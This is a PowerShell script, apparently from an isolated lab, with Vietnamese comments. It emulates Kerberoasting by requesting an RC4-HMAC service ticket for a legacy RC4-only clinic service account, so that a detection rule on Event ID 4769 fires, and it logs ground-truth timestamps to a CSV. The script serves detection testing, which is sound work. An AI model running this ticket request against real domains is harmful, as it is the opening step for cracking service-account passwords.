<#
.SYNOPSIS
    attack_rc4_downgrade_0x17.ps1
    Kich ban 2A (DEFAULT / loud): Kerberoasting lay ve RC4-HMAC (0x17) nham vao tai khoan dich vu
    LEGACY chi ho tro RC4 (SVC_LIS_Lab, SPN HTTP/lis.clinic.local). Sinh Event ID 4769 voi
    TicketEncryptionType = 0x17 -> V1 (SC2-V1) bat.
.NOTES
    Lab co lap. MITRE: T1558.003. Chay trong ngu canh tai khoan da chiem (ví dụ BS_BacSi001 @ WS01).

    VI SAO KHONG DUNG RUBEUS /tgtdeleg NUA: log that (thu 15/12) cho thay /tgtdeleg nham mot tai khoan
    da bat AES tra ve ve 0x12 (AES) chu KHONG phai 0x17 tren DC Windows Server 2022 -> V1 (loc 0x17) khong bat.
    Thay vao do 2A nham tai khoan LEGACY CHI RC4: KDC buoc cap ve RC4 (0x17) ngay ca khi xin bang .NET native
    (KerberosRequestorSecurityToken), nen khong can tool ngoai. Day la cau hinh legacy co that o phong kham
    (dich vu cu chua nang AES), dung rui ro ma CVE-2026-20833 va luat SC2-V1 nham toi.
    Cau hinh RC4-only: Import-ClinicADUsers.ps1 muc 4.4. Chi tiet: README.md + docs/PROVENANCE_detection_rules.md.
#>

$ErrorActionPreference = "SilentlyContinue"
$Spn = "HTTP/lis.clinic.local"   # SVC_LIS_Lab - tai khoan legacy chi RC4

Write-Host "[*] [SC2-2A DEFAULT] Kerberoast lay ve RC4 0x17 nham $Spn (tai khoan legacy chi RC4; muc tieu: V1 bat trung)." -ForegroundColor Cyan
Write-Host "    BAT DAU: $(Get-Date -Format 'o')" -ForegroundColor Yellow

# Ghi moc ground truth ra CSV de gan nhan .evtx
$GtFile = "C:\ground_truth.csv"
if (-not (Test-Path $GtFile)) { "timestamp,scenario,phase" | Set-Content -Path $GtFile -Encoding UTF8 }
"$(Get-Date -Format 'o'),SC2-2A,START" | Add-Content -Path $GtFile

# Xin ve TGS bang .NET native. Vi SVC_LIS_Lab chi ho tro RC4, KDC cap ve 0x17 (khong the AES) -> V1 bat.
Add-Type -AssemblyName System.IdentityModel
klist purge | Out-Null   # xoa ve cu de chac chan sinh TGS-REQ moi (4769)
try {
    $token = New-Object System.IdentityModel.Tokens.KerberosRequestorSecurityToken -ArgumentList $Spn
    Write-Host "    Da xin duoc ve TGS cho $Spn (du kien 0x17 RC4). Token Id: $($token.Id)" -ForegroundColor Gray
} catch {
    Write-Warning "Khong xin duoc ve cho $Spn. Kiem SPN da gan chua: setspn -Q $Spn (SVC_LIS_Lab, Import-ClinicADUsers.ps1 muc 2.1b/4.4)."
}

"$(Get-Date -Format 'o'),SC2-2A,END" | Add-Content -Path $GtFile

Write-Host "    KET THUC: $(Get-Date -Format 'o')" -ForegroundColor Yellow
Write-Host "[+] [SC2-2A] Xong. Kiem tra DC01 -> Security log -> Event ID 4769, ServiceName SVC_LIS_Lab, TicketEncryptionType 0x17." -ForegroundColor Green
